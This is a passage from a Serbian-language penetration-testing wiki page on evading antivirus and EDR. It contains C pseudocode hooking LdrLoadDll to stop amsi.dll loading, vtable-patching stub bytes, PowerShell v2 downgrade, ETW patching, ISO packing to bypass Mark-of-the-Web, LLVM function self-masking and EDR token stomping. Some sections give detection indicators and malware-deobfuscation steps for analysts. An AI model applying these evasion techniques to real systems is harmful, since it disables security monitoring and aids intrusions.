Још један начин заобилажења унутар процеса не мења улазну тачку `AmsiScanBuffer`. У пријављеном 64-битном .NET учитавачу, AMSI COM објекат се креира из CLSID-а `fdb00e52-a214-4aa1-8fba-4357bb0072ec`; `Marshal.GetIUnknownForObject()` даје показивач на интерфејс, а његов слот у табели виртуелних функција на померају `0x18` користи се као циљ позива за скенирање. Учитавач закрпљује изворни показивач функције `Console.Clear()` малим x64 стубом, мења тај унос у табели виртуелних функција тако да показује на стуб помоћу `VirtualProtect()`, а затим враћа првобитну заштиту странице. Предуслови су и ширина 64-битног показивача и очекивани COM распоред; ово није универзално померање које важи за произвољне AMSI интерфејсе или верзије. Раније уочене фазе су [учитавање потписаног AppDomainManager пратећег фајла](windows-local-privilege-escalation/dll-hijacking/#signed-appdomainmanager-type-as-a-configuration-file-gadget) и [десеријализација RESX-а](../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml).<sup>[[51]](#references)</sup>

Уочени бајтови стуба су `41 C7 00 01 00 00 00 33 C0 C3`: уписују **1** у показивач резултата у `r8` и враћају **0** у `eax`. Стога се у пријављеној тврдњи да је резултат скенирања `AMSI_RESULT_CLEAN` (0) меша повратна вредност `S_OK` са излазном енумерацијом. Према документованом редоследу вредности `AMSI_RESULT`, резултат **1** је `AMSI_RESULT_NOT_DETECTED`; и даље је испод прага детекције.<sup>[[51]](#references)[[52]](#references)[[53]](#references)</sup>

### <span class="translation-source-anchor" id="blokiranje-amsi-ja-sprečavanjem-učitavanja-amsidll-ldrloaddll-hook"></span><span class="translation-source-anchor" id="blocking-amsi-by-preventing-amsidll-load-ldrloaddll-hook"></span>Блокирање AMSI-ја спречавањем учитавања amsi.dll (кука LdrLoadDll)

AMSI се иницијализује тек након што се `amsi.dll` учита у текући процес. Робусна метода заобилажења независна од језика јесте постављање корисничке куке на `ntdll!LdrLoadDll`, која враћа грешку када је тражени модул `amsi.dll`. Због тога се AMSI никада не учитава и тај процес не врши скенирања.<sup>[[23]](#references)</sup>

Нацрт имплементације (псеудокод за x64 C/C++):
```c
#include <windows.h>
#include <winternl.h>

typedef NTSTATUS (NTAPI *pLdrLoadDll)(PWSTR, ULONG, PUNICODE_STRING, PHANDLE);
static pLdrLoadDll realLdrLoadDll;

NTSTATUS NTAPI Hook_LdrLoadDll(PWSTR path, ULONG flags, PUNICODE_STRING module, PHANDLE handle){
    if (module && module->Buffer){
        UNICODE_STRING amsi; RtlInitUnicodeString(&amsi, L"amsi.dll");
        if (RtlEqualUnicodeString(module, &amsi, TRUE)){
            // Pretend the DLL cannot be found → AMSI never initialises in this process
            return STATUS_DLL_NOT_FOUND; // 0xC0000135
        }
    }
    return realLdrLoadDll(path, flags, module, handle);
}

void InstallHook(){
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    realLdrLoadDll = (pLdrLoadDll)GetProcAddress(ntdll, "LdrLoadDll");
    // Apply inline trampoline or IAT patching to redirect to Hook_LdrLoadDll
    // e.g., Microsoft Detours / MinHook / custom 14‑byte jmp thunk
}
```
Napomene
- Ради у PowerShell-у, WScript/CScript-у и прилагођеним учитавачима (за све што би иначе учитало AMSI).
- Употребите заједно са прослеђивањем скрипти преко стандардног улаза (`PowerShell.exe -NoProfile -NonInteractive -Command -`) да бисте избегли дугачке трагове у командној линији.
- Примећена је употреба код учитавача покренутих преко LOLBin алата (нпр. `regsvr32` позива `DllRegisterServer`).

Алат **[https://github.com/Flangvik/AMSI.fail](https://github.com/Flangvik/AMSI.fail)** такође генерише скрипту за заобилажење AMSI-ја.
Алат **[https://amsibypass.com/](https://amsibypass.com/)** такође генерише скрипту за заобилажење AMSI-ја која избегава потписе тако што насумично генерише кориснички дефинисане функције, променљиве и изразе са знаковима, а такође насумично мења величину слова у PowerShell кључним речима како би избегла потписе.

**Уклоните откривени потпис**

Možete koristiti alat kao što su **[https://github.com/cobbr/PSAmsi](https://github.com/cobbr/PSAmsi)** i **[https://github.com/RythmStick/AMSITrigger](https://github.com/RythmStick/AMSITrigger)** da biste uklonili otkriveni AMSI potpis iz memorije trenutnog procesa. Ovaj alat radi tako što skenira memoriju trenutnog procesa u potrazi za AMSI potpisom, a zatim ga prepisuje NOP instrukcijama, čime ga efektivno uklanja iz memorije.

**AV/EDR proizvodi koji koriste AMSI**

Spisak AV/EDR proizvoda koji koriste AMSI možete pronaći **[https://github.com/subat0mik/whoamsi](https://github.com/subat0mik/whoamsi)**.

**Koristite PowerShell verziju 2**
Ako koristite PowerShell verziju 2, AMSI se neće učitati, pa možete pokretati skripte bez AMSI skeniranja. To možete uraditi ovako:

```bash
powershell.exe -version 2
```

## <span class="translation-source-anchor" id="powershell-logging"></span><span class="translation-source-anchor" id="ps-logging"></span>PS evidentiranje

Evidentiranje u PowerShell-u je funkcija koja omogućava beleženje svih PowerShell komandi izvršenih na sistemu. To može biti korisno za potrebe revizije i otklanjanja problema, ali može predstavljati i **problem za napadače koji žele da izbegnu otkrivanje**.

Da biste zaobišli evidentiranje u PowerShell-u, možete koristiti sledeće tehnike:

- **Onemogućite transkripciju i evidentiranje modula u PowerShell-u**: U tu svrhu možete koristiti alat kao što je [https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs](https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs).
- **Koristite PowerShell verziju 2**: Ako koristite PowerShell verziju 2, AMSI se neće učitati, pa možete pokretati skripte bez AMSI skeniranja. To možete uraditi ovako: `powershell.exe -version 2`
- **Koristite neupravljanu PowerShell sesiju**: Koristite [UnmanagedPowerShell](https://github.com/leechristensen/UnmanagedPowerShell) za hostovanje PowerShell-a bez pokretanja procesa `powershell.exe` (pristup koji koristi `powerpick` iz alata Cobalt Strike). Ovim se zaobilaze kontrole vezane konkretno za proces `powershell.exe`, ali se time ne onemogućavaju automatski AMSI, evidentiranje blokova skripti niti sve druge PowerShell zaštite; obuhvat zavisi od okruženja za izvršavanje i implementacije hosta.


## <span class="translation-source-anchor" id="obfuskacija"></span><span class="translation-source-anchor" id="obfuscation"></span>Zamagljivanje

> [!TIP]
> Nekoliko tehnika zamagljivanja oslanja se na šifrovanje podataka, što povećava entropiju binarne datoteke i olakšava AV/EDR sistemima da je otkriju. Budite oprezni s tim i možda primenjujte šifrovanje samo na određene delove koda koji su osetljivi ili ih treba sakriti.

### <span class="translation-source-anchor" id="deobfuskacija-net-binarnih-datoteka-zaštićenih-pomoću-confuserex"></span><span class="translation-source-anchor" id="deobfuscating-confuserex-protected-net-binaries"></span>Dezamagljivanje .NET binarnih datoteka zaštićenih ConfuserEx-om

Prilikom analize malvera koji koristi ConfuserEx 2 (ili komercijalne izvedene verzije), često se nailazi na nekoliko slojeva zaštite koji blokiraju dekompilatore i sandbox okruženja.  Tok rada u nastavku pouzdano **obnavlja IL gotovo u izvornom obliku** , koji se zatim može dekompilirati u C# pomoću alata kao što su dnSpy ili ILSpy.<sup>[[10]](#references)</sup>

1.  Uklanjanje zaštite od neovlašćenih izmena – ConfuserEx šifruje svako *telo metode* i dešifruje ga unutar statičkog konstruktora *modula* (`<Module>.cctor`).  Takođe menja kontrolnu sumu PE datoteke, pa svaka izmena dovodi do pada programa.  Koristite **AntiTamperKiller** da biste pronašli šifrovane tabele metapodataka, rekonstruisali XOR ključeve i ponovo zapisali čistu sklopku:
   ```bash
   # https://github.com/wwh1004/AntiTamperKiller
   python AntiTamperKiller.py Confused.exe Confused.clean.exe
   ```
   Izlaz sadrži 6 parametara zaštite od neovlašćenih izmena (`key0-key3`, `nameHash`, `internKey`) koji mogu biti korisni pri izradi sopstvenog alata za raspakivanje.

2.  Obnavljanje simbola i toka kontrole – prosledite *čistu* datoteku alatu **de4dot-cex** (izvedenoj verziji de4dot-a koja podržava ConfuserEx).
   ```bash
   de4dot-cex -p crx Confused.clean.exe -o Confused.de4dot.exe
   ```
   Opcije:
     • `-p crx` – bira profil ConfuserEx 2
     • de4dot će poništiti spljoštavanje toka kontrole, vratiti izvorne prostore imena, klase i nazive promenljivih i dešifrovati konstantne tekstualne nizove.

3.  Uklanjanje proxy poziva – ConfuserEx zamenjuje direktne pozive metoda jednostavnim omotačima (tzv. *proxy pozivima*) kako bi dodatno otežao dekompilaciju. Uklonite ih pomoću alata **ProxyCall-Remover**:
   ```bash
   ProxyCall-Remover.exe Confused.de4dot.exe Confused.fixed.exe
   ```
   Nakon ovog koraka trebalo bi da uočite uobičajene .NET API-je, kao što su `Convert.FromBase64String` ili `AES.Create()`, umesto neprozirnih funkcija-omotača (`Class8.smethod_10`, …).

4.  Ručno čišćenje – pokrenite dobijeni binarni fajl u dnSpy-ju i potražite velike Base64 blokove ili upotrebu `RijndaelManaged`/`TripleDESCryptoServiceProvider` da biste pronašli *stvarni* payload. Često ga malver čuva kao bajtni niz kodiran u TLV formatu, inicijalizovan unutar `<Module>.byte_0`.

Gorenavedeni niz obnavlja tok izvršavanja **bez** potrebe za pokretanjem zlonamernog uzorka – što je korisno pri radu na radnoj stanici koja nije povezana na mrežu.

> 🛈 ConfuserEx generiše prilagođeni atribut pod nazivom `ConfusedByAttribute`, koji može da se koristi kao IOC za automatsku trijažu uzoraka.

#### <span class="translation-source-anchor" id="one-liner"></span>Jednolinijska komanda
```bash
autotok.sh Confused.exe  # wrapper that performs the 3 steps above sequentially
```

---

- [**InvisibilityCloak**](https://github.com/h4wkst3r/InvisibilityCloak)**: C# obfuskator**
- [**Obfuscator-LLVM**](https://github.com/obfuscator-llvm/obfuscator): Cilj ovog projekta je da obezbedi otvorenu verziju paketa alata za kompajliranje [LLVM](http://www.llvm.org/), koja omogućava veću bezbednost softvera pomoću [obfuskacije koda](<http://en.wikipedia.org/wiki/Obfuscation_(software)>) i zaštite od neovlašćenih izmena.
- [**ADVobfuscator**](https://github.com/andrivet/ADVobfuscator): ADVobfuscator pokazuje kako se jezikom `C++11/14` može generisati obfuskovani kod tokom kompajliranja, bez upotrebe spoljašnjih alata i bez izmena kompajlera.
- [**obfy**](https://github.com/fritzone/obfy): Dodaje sloj obfuskovanih operacija generisanih pomoću okvira za metaprogramiranje C++ šablona, što će osobi koja želi da razbije aplikaciju malo otežati posao.
- [**Alcatraz**](https://github.com/weak1337/Alcatraz)**:** Alcatraz je obfuskator x64 binarnih fajlova koji može da obfuskuje razne PE fajlove, uključujući .exe, .dll i .sys.
- [**metame**](https://github.com/a0rtega/metame): Metame je jednostavan mehanizam za metamorfni kod namenjen proizvoljnim izvršnim fajlovima.
- [**ropfuscator**](https://github.com/ropfuscator/ropfuscator): ROPfuscator je okvir za finozrnastu obfuskaciju koda za jezike koje podržava LLVM, a koristi ROP (programiranje orijentisano na povratak). ROPfuscator obfuskuje program na nivou asemblerskog koda tako što uobičajene instrukcije pretvara u ROP lance i time narušava naše intuitivno shvatanje uobičajenog toka kontrole.
- [**Nimcrypt**](https://github.com/icyguider/nimcrypt): Nimcrypt je .NET PE kripter napisan u jeziku Nim.
- [**inceptor**](https://github.com/klezVirus/inceptor)**:** Inceptor može da konvertuje postojeće EXE/DLL fajlove u šel-kod, a zatim da ih učita.

### <span class="translation-source-anchor" id="llvm-compiler-assisted-per-function-self-masking"></span>Samomaskiranje svake funkcije uz pomoć LLVM kompajlera

Umesto da se maskira ceo implant samo dok je neaktivan, izmenjena pozadinska komponenta LLVM X86 može da drži odabrane funkcije XOR-maskiranima kad god nisu aktivne. PoC Function Peekaboo bira demanglovana imena koja sadrže `REG_`, umeće pozicione nezavisne ulazne i izlazne stubove oko konačnog mašinskog koda i generiše jedan zajednički rukovalac za maskiranje u `.text`; potpisi na nivou izvornog koda i konvencija pozivanja Windows x64 ostaju neizmenjeni.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="backend-control-flow-transformation"></span>Transformacija toka kontrole u pozadinskoj komponenti

Ovo treba raditi nakon izbora instrukcija i optimizacije, jer transformacija mora da obuhvati **svako emitovano vraćanje** i da zna tačan x86 raspored. Predemisioni `MachineFunctionPass` pronalazi poslednju `MachineInstr::isReturn()`, briše je tako da se završna putanja nastavlja u dodatni epilog i zamenjuje ranija vraćanja sa `JMP_1 handler`. Zadržite svako uklanjanje steka/okvira koje generiše kompajler pre svakog vraćanja; preusmerite samo samu instrukciju vraćanja.<sup>[[38]](#references)[[39]](#references)</sup>

`X86AsmPrinter::emitFunctionBodyStart()` и `emitFunctionBodyEnd()` генеришу заглавне и завршне делове за сваку функцију, док `emitEndOfAsmFile()` генерише обрађивач. Симболи дељени између фаза генерисања омогућавају да грана у прологу циља накнадни епилог; за ручно генерисани блиски `je` упишите `0F 84`, а затим четворобајтни MC израз `target - address_after_je`. Позиви и скокови до обрађивача могу се уместо тога генерисати као `MCInst` објекти (`CALL64pcrel32` и `JMP_1`). Пролаз мора да врати `false` за функцију која није изабрана ако ништа није променио; PoC погрешно враћа `true` у том случају.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="metadata-and-pre-crt-initialization"></span>Метаподаци и иницијализација пре CRT-а

PoC смешта XOR кључ и записе од 16 бајтова, који садрже показивач на функцију са релокацијом учитаном од стране учитавача и дужину за време извршавања, у `.funcmeta`. Иако је C поље типа `uint32_t`, обрађивач приступа QWORD-у на померају записа `+8`, захватајући дужину и њено допуњавање, и помера се кроз записе у корацима од `0x10`. Имена одељака PE-а заузимају само осам бајтова, па претрага током извршавања види `.funcmet`. Спољни алат за закрпе додаје извршни одељак `.stub`, чува стари RVA улазне тачке у њему и преусмерава `AddressOfEntryPoint`; PIC рутина добија основну адресу слике преко `gs:[0x60]` → `[PEB+0x10]`, претражује увозе PE32+ да би разрешила већ увезену функцију `VirtualProtect` и покреће се пре CRT-а.<sup>[[38]](#references)[[39]](#references)</sup>

Иницијализација поставља стражарску вредност у `gs:[0xE8]` и позива сваку функцију из метаподатака. Њен трајно читљив пролог бележи почетак функције у `gs:[0xF0]`, препознаје стражарску вредност и прескаче тело које је још увек нешифровано. Епилог затим користи `call handler`; након што обрађивач сачува 13 регистара (`0x68` бајтова), повратна адреса на `[rsp+0x68]` представља крај трансформисане функције, па се `end - start` може уписати у њен запис метаподатака. Рутина брише стражарску вредност и скаче на `ImageBase + original_entry_point_RVA` након што су сва тела маскирана.<sup>[[38]](#references)[[39]](#references)</sup>

Током уобичајеног позива, пролог позива исти симетрични обрађивач да би декодирао тело. Завршна путања наставља у додати епилог, док се свако раније враћање преусмерава директно на заједнички обрађивач. Уобичајени епилог такође користи `jmp handler` уместо `call`, па након поновног маскирања, обрађивачев `ret` преузима повратну адресу првобитног позиваоца и чува резултат функције у `RAX`.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="masking-primitive-and-analysis-indicators"></span>Примитив за маскирање и показатељи за анализу

Обрађивач проналази тренутни запис, прескаче фиксни видљиви пролог (у овој верзији дуг `0x46` бајтова), мења остатак у `PAGE_EXECUTE_READWRITE`, XOR-ује га бајт по бајт доњим бајтом кључа, а затим поставља заштиту на `PAGE_EXECUTE_READ`. Зато иста петља декодира при уласку и кодира при сваком уобичајеном изласку.<sup>[[38]](#references)[[39]](#references)</sup>

Показатељи овог дизајна са високом вероватноћом обухватају:<sup>[[38]](#references)[[39]](#references)</sup>

- улазну тачку унутар извршног одељка `.stub` и одељак `.funcmet` који садржи кључ и релокиране показиваче на `.text`;
- PEB, табелу увоза и табелу одељака рашчлањене пре CRT-а, након чега следе позиви преко сваког показивача из метаподатака;
- истоветне PIC прологе са `call`/`pop` и бројна места повратка преусмерена на један обрађивач;
- upisuje u `gs:[0xE8]`, `gs:[0xF0]` i `gs:[0xF8]`, nakon čega slede ponovljene `VirtualProtect` promene zaštite i upisivanje bajtova XOR operacijom u izvršne stranice koje podržavaju slike.

Ovo je izbegavanje memorijskih skenera, a ne kriptografska zaštita: zakrpljena datoteka i dalje sadrži originalni sadržaj u otvorenom obliku, a debager može da postavi prekid na `VirtualProtect` ili XOR petlju i sačuva aktivnu funkciju. Jednobajtni XOR, čitljivi metapodaci i fiksna granica `0x46` takođe omogućavaju jednostavan oporavak van mreže.<sup>[[38]](#references)[[39]](#references)</sup>

> [!WARNING]
> TEB slotovi u PoC-u su lokalni za nit, ali izmenjene stranice koda važe za ceo proces. Zato istovremeni ili rekurzivni ulazak može ponovo da obrne instrukcije dok se izvršava drugi poziv; izuzeci i nenormalni izlazi takođe mogu da zaobiđu ponovno maskiranje. Robustna implementacija mora da sinhronizuje promene, da vrati zaštitu koju je zaista vratio `lpflOldProtect`, da izbegava dužine stubova zadate unapred, da proveri putanje i za `call` i za `jmp` u pogledu poravnanja steka na x64 i da pozove `FlushInstructionCache` nakon ponovnog upisivanja izvršnih bajtova. Microsoft izričito prepušta pozivaocu odgovornost za koherentnost keša instrukcija kada se izvršni kôd izmeni.<sup>[[38]](#references)[[39]](#references)[[40]](#references)</sup>

## <span class="translation-source-anchor" id="smartscreen--motw"></span>SmartScreen i MoTW

Možda ste videli ovaj ekran prilikom preuzimanja nekih izvršnih datoteka sa interneta i njihovog pokretanja.

Microsoft Defender SmartScreen je bezbednosni mehanizam namenjen zaštiti krajnjeg korisnika od pokretanja potencijalno zlonamernih aplikacija.

<figure><img src="../images/image (664).png" alt=""><figcaption></figcaption></figure>

SmartScreen uglavnom funkcioniše na osnovu reputacije, što znači da će aplikacije koje se retko preuzimaju aktivirati SmartScreen, koji će upozoriti krajnjeg korisnika i sprečiti ga da pokrene datoteku (iako se datoteka ipak može pokrenuti klikom na „Više informacija -> Pokreni ipak“).

**MoTW** (Mark of The Web — oznaka veba) je [alternativni tok podataka NTFS-a](<https://en.wikipedia.org/wiki/NTFS#Alternate_data_stream_(ADS)>) pod nazivom Zone.Identifier, koji se automatski kreira pri preuzimanju datoteka sa interneta, zajedno sa URL adresom sa koje je datoteka preuzeta.

<figure><img src="../images/image (237).png" alt=""><figcaption><p>Provera ADS-a Zone.Identifier za datoteku preuzetu sa interneta.</p></figcaption></figure>

> [!TIP]
> Važno je napomenuti da izvršne datoteke potpisane **pouzdanim** sertifikatom za potpisivanje **neće aktivirati SmartScreen**.

Veoma efikasan način da sprečite da vaši korisni sadržaji dobiju oznaku Mark of The Web jeste da ih upakujete u neku vrstu kontejnera, kao što je ISO. Razlog je to što se Mark-of-the-Web (MOTW) **ne može** primeniti na **volumene koji nisu NTFS** .

<figure><img src="../images/image (640).png" alt=""><figcaption></figcaption></figure>

[**PackMyPayload**](https://github.com/mgeeky/PackMyPayload/) je alat koji pakuje korisne sadržaje u izlazne kontejnere kako bi zaobišao oznaku Mark-of-the-Web.

Primer upotrebe:

```bash
PS C:\Tools\PackMyPayload> python .\PackMyPayload.py .\TotallyLegitApp.exe container.iso

+      o     +              o   +      o     +              o
    +             o     +           +             o     +         +
    o  +           +        +           o  +           +          o
-_-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-_-_-_-_-_-_-_,------,      o
   :: PACK MY PAYLOAD (1.1.0)       -_-_-_-_-_-_-|   /\_/\
   for all your container cravings   -_-_-_-_-_-~|__( ^ .^)  +    +
-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-__-_-_-_-_-_-_-''  ''
+      o         o   +       o       +      o         o   +       o
+      o            +      o    ~   Mariusz Banach / mgeeky    o
o      ~     +           ~          <mb [at] binary-offensive.com>
    o           +                         o           +           +

[.] Packaging input file to output .iso (iso)...
Burning file onto ISO:
    Adding file: /TotallyLegitApp.exe

[+] Generated file written to (size: 3420160): container.iso
```

Evo demonstracije zaobilaženja SmartScreen-a pakovanjem korisnih sadržaja u ISO datoteke pomoću alata [PackMyPayload](https://github.com/mgeeky/PackMyPayload/)

<figure><img src="../images/packmypayload_demo.gif" alt=""><figcaption></figcaption></figure>

## ETW

Event Tracing for Windows (ETW) je moćan mehanizam za beleženje u Windows-u koji aplikacijama i sistemskim komponentama omogućava da **beleže događaje**. Međutim, bezbednosni proizvodi mogu da ga koriste i za praćenje i otkrivanje zlonamernih aktivnosti.

Slično tome kako se AMSI onemogućava (zaobilazi), moguće je i da funkcija **`EtwEventWrite`** procesa u korisničkom prostoru odmah vrati kontrolu bez beleženja događaja. To se postiže zakrpljivanjem funkcije u memoriji tako da se odmah vrati, čime se efektivno onemogućava ETW beleženje za taj proces.

Više informacija možete pronaći u **[https://blog.xpnsec.com/hiding-your-dotnet-etw/](https://blog.xpnsec.com/hiding-your-dotnet-etw/) i [https://github.com/repnz/etw-providers-docs/](https://github.com/repnz/etw-providers-docs/)**.<sup>[[33]](#references)[[34]](#references)</sup>


## <span class="translation-source-anchor" id="refleksija-c-assembly-ja"></span><span class="translation-source-anchor" id="c-assembly-reflection"></span>Refleksija C# asembla

Učitavanje C# binarnih datoteka u memoriju poznato je već dugo i još uvek predstavlja veoma dobar način za pokretanje posteksploatacionih alata bez otkrivanja od strane antivirusnog softvera.

Пошто ће се корисни терет учитати директно у меморију, без приступа диску, мораћемо да водимо рачуна само о закрпљавању AMSI-ја за цео процес.

Већина C2 оквира (sliver, Covenant, metasploit, CobaltStrike, Havoc итд.) већ омогућава директно извршавање C# склопова у меморији, али постоји неколико начина да се то уради:

- **Fork\&Pokreni**

То подразумева **покретање новог жртвеног процеса**, убризгавање злонамерног кода после експлоатације у тај нови процес, извршавање тог кода и гашење новог процеса по завршетку. Ово има и предности и недостатке. Предност методе раздвајања и покретања је у томе што се извршавање одвија **изван** процеса нашег Beacon импланта. То значи да, ако нешто пође по злу током радње после експлоатације или буде откривено, постоји **знатно већа вероватноћа** да ће наш **имплант преживети.** Недостатак је **већа вероватноћа** да ће вас открити **детекције засноване на понашању**.

<figure><img src="../images/image (215).png" alt=""><figcaption></figcaption></figure>

- **У линији**

Ради се о убризгавању злонамерног кода после експлоатације **у сопствени процес**. Тако можете да избегнете покретање новог процеса и његово скенирање антивирусом, али недостатак је што, ако нешто пође по злу током извршавања корисног терета, постоји **знатно већа вероватноћа** да ћете **изгубити beacon** јер се процес може срушити.

<figure><img src="../images/image (1136).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> Ако желите да сазнате више о учитавању C# склопова, погледајте овај чланак [https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/](https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/) и њихов BOF InlineExecute-Assembly ([https://github.com/xforcered/InlineExecute-Assembly](https://github.com/xforcered/InlineExecute-Assembly))

C# склопове можете да учитате и **из PowerShell-а**; погледајте [Invoke-SharpLoader](https://github.com/S3cur3Th1sSh1t/Invoke-SharpLoader) и [видео S3cur3th1sSh1t-а](https://www.youtube.com/watch?v=oe11Q-3Akuk).

## <span class="translation-source-anchor" id="prepakovanje-net-alata-u-webassembly-pomoću-nativeaot-a-wasmforge"></span><span class="translation-source-anchor" id="nativeaot-webassembly-repackaging-of-net-tools-wasmforge"></span>Препакивање .NET алата у WebAssembly помоћу NativeAOT-а (WasmForge)

Уобичајене технике `execute-assembly` задржавају препознатљив MSIL и на крају иницијализују CLR. **WasmForge** уместо тога мења окружење за извршавање: пребацује C# пројекат на експериментални циљ NativeAOT-LLVM WASI, компајлира га унапред у WebAssembly и уграђује тај модул у Windows PE хост заснован на Wazero. Резултујућем процесу нису потребни CLR, JIT ни `dotnet` хост циљног система, па правила заснована само на именима управљаних склопова, учитавању CLR-а, AMSI-ју или .NET ETW-у губе директан увид. Ово је техника заобилажења детекције и препакивања, а не заобилажење границе привилегија — гост задржава дозволе оригиналног алата и видљиво понашање на нивоу ОС-а.<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="izgradnja-c-projekta"></span><span class="translation-source-anchor" id="building-a-c-project"></span>Изградња C# пројекта

Препоручује се изградња у Docker окружењу пројекта јер оно садржи .NET 10 SDK, NativeAOT-LLVM workload, WASI SDK 24.0, линкер и зависности за потписивање. `.csproj` се аутоматски открива; једнократна изградња обавља миграцију, закрпе компатибилности, компајлирање у WASM, прављење PE датотеке и потписивање.<sup>[[45]](#references)</sup>

```bash
# From the WasmForge repository
make docker-build
make docker-run DOCKER_SRC=/path/to/Seatbelt DOCKER_PROJECT=seatbelt

# Equivalent direct build when all prerequisites are installed
GOOS=windows GOARCH=amd64 ./wasmforge build --win32-apis \
  -o seatbelt.exe /path/to/Seatbelt/Seatbelt/
```

Ради отклањања проблема или прегледа генерисаног кода, поделите поступак на `wasmforge dotnet-migrate <dir>`, `wasmforge dotnet-patch <dir>`, `dotnet publish -c Release -r wasi-wasm` и завршни `wasmforge build --wasm <module> --nativeaot --win32-apis -o <output.exe>`. Слика за изградњу користи и омотач `wasm-component-ld` да би се избегло кодирање компоненти WASI Preview 2 и произвео обичан модул који очекује уграђено окружење за извршавање.<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="povezivanje-wasm32-c-a-sa-x64-win32"></span><span class="translation-source-anchor" id="bridging-wasm32-c-to-x64-win32"></span>Повезивање wasm32 C# кода са x64 Win32

Ово није транспарентно поновно компајлирање. NativeAOT-WASI нема неке функције BCL-а усмерене на Windows или их мења, а гост wasm32 обично додељује четворобајтне слотове за показиваче, док x64 API-ји могу да враћају осмобајтне показиваче. WasmForge решава оба проблема помоћу следећих генерисаних слојева:<sup>[[44]](#references)</sup>

1. Изворни patcher исправља семантичке разлике специфичне за AOT и преусмерава неподржане позиве за registry, pipes, WMI, identity, directory-service, file-version, LSA и сличне позиве на `Wf*` помоћне функције.
2. P/Invoke скенер генерише NativeAOT мапирања `DirectPInvoke`, тако да се позиви `[DllImport]` повезују са C bridge симболима укљученим у линковање, уместо да се декларисани DLL динамички учитава унутар гостујућег окружења.
3. Показивачи везани за хост користе `ulong` у C#-у и `uint64_t` у C-у. Генерички диспечер прослеђује позив хостовом Win32 руковаоцу; `out8_mask` означава стварна излазна поља од осам бајтова чије горње половине морају да се сачувају. За неозначене излазе облика wasm32 користи се заштита помоћу прављења и враћања снимка, како упис x64 не би оштетио суседна четири бајта.
4. Наменски мостови ка хосту обрађују операције које не одговарају генеричком прослеђивању системских позива, као што су приступ LSA кешу тикета, Kerberos/BCrypt операције са структурираним резултатима, TCP саобраћај до KDC-а и LDAP упити.

На пример, омотач за `version.dll!VerQueryValueW` прослеђује четири хост адресе и поставља битове 2 и 3 (`0xC`), јер су показивач на вредност и дужина излазна поља од осам бајтова. Сам омотач остаје генерички и прослеђује назив DLL-а, назив извоза, аргументе и маску функцији `wf_call_v2`; хост обавља превођење показивача и позива изворни API.<sup>[[44]](#references)</sup>

```c
uint32_t version_VerQueryValueW_v2(uint64_t block, uint64_t subblock,
    uint64_t value_out, uint64_t length_out) {
    return (uint32_t)wf_call_v2("version.dll", "VerQueryValueW", 4,
        0xC, block, subblock, value_out, length_out);
}
```

### <span class="translation-source-anchor" id="ograničenja-i-tačke-za-preusmeravanje-detekcije"></span><span class="translation-source-anchor" id="limitations-and-detection-pivots"></span>Ограничења и тачке за детекцију

Код који интензивно користи рефлексију, динамичко учитавање склопова, произвољни изворни повратни позиви и сложене x64 структуре враћене у WASM меморију и даље могу захтевати закрпе за појединачне алате или потпуно отказати. Генерички WASI Preview 2 сокети могу такође да стигну до празних stub функција, па подржани алати користе хостове shim-ове специфичне за протокол. Проверите сваку команду у односу на изворну верзију, уместо да претпостављате да су функције у потпуности усклађене.<sup>[[44]](#references)[[45]](#references)</sup>

Ова техника помера телеметрију, али не чини payload невидљивим. Детекција се може усмерити на PE који садржи или материјализује WASM модул, понашање налик Wazero окружењу, неуобичајену алокацију и копирање меморије између хоста и госта, генеричко директно прослеђивање Win32 позива, неправилности у потписима и PE ресурсима, као и резултујуће API позиве и мрежни саобраћај. Зато одсуство CLR-load, AMSI или .NET ETW догађаја не треба сматрати доказом да је процес безопасан.<sup>[[44]](#references)</sup>

## <span class="translation-source-anchor" id="korišćenje-drugih-programskih-jezika"></span><span class="translation-source-anchor" id="using-other-programming-languages"></span>Коришћење других програмских језика

Као што је предложено у [**https://github.com/deeexcee-io/LOI-Bins**](https://github.com/deeexcee-io/LOI-Bins), могуће је извршавати злонамерни код написан у другим језицима тако што се компромитованој машини омогући приступ **интерпретаторском окружењу инсталираном на SMB дељеном ресурсу под контролом нападача**.

Омогућавањем приступа извршним датотекама интерпретатора и окружењу на SMB дељеном ресурсу можете **извршавати произвољан код у овим језицима у меморији** компромитоване машине.

У репозиторијуму се наводи: Defender и даље скенира скрипте, али коришћењем Go-а, Java-е, PHP-а итд. имамо **већу флексибилност за заобилажење статичких потписа**. Тестирање насумичних, неофускованих скрипти за обрнуту љуску у овим језицима било је успешно.

## <span class="translation-source-anchor" id="ponovno-hostovanje-webassembly-ja-radi-izbegavanja-statičke-analize"></span><span class="translation-source-anchor" id="webassembly-re-hosting-for-static-analysis-evasion"></span>Поновно хостовање WebAssembly-а ради избегавања статичке анализе

<a id="bridging-linear-memory-to-native-apis"></a>
<a id="per-build-wasm-vm-polymorphism"></a>
<a id="camouflaging-the-outer-go-executable"></a>

{{#ref}}
virtualized-payload-execution.md#webassembly-re-hosting-for-static-analysis-evasion
{{#endref}}

## <span class="translation-source-anchor" id="tokenstomping"></span>Манипулација токеном

Манипулација токеном мења токен за приступ безбедносног производа, као што су EDR или AV. Смањење привилегија токена може оставити процес активним, а истовремено га спречити да обавља привилеговане радње провере или санације.

Да би се то спречило, Windows би могао да **спречи спољне процесе** да прибаве ручке за токене безбедносних процеса.

- [**https://github.com/pwn1sher/KillDefender/**](https://github.com/pwn1sher/KillDefender/)
- [**https://github.com/MartinIngesen/TokenStomp**](https://github.com/MartinIngesen/TokenStomp)
- [**https://github.com/nick-frischkorn/TokenStripBOF**](https://github.com/nick-frischkorn/TokenStripBOF)

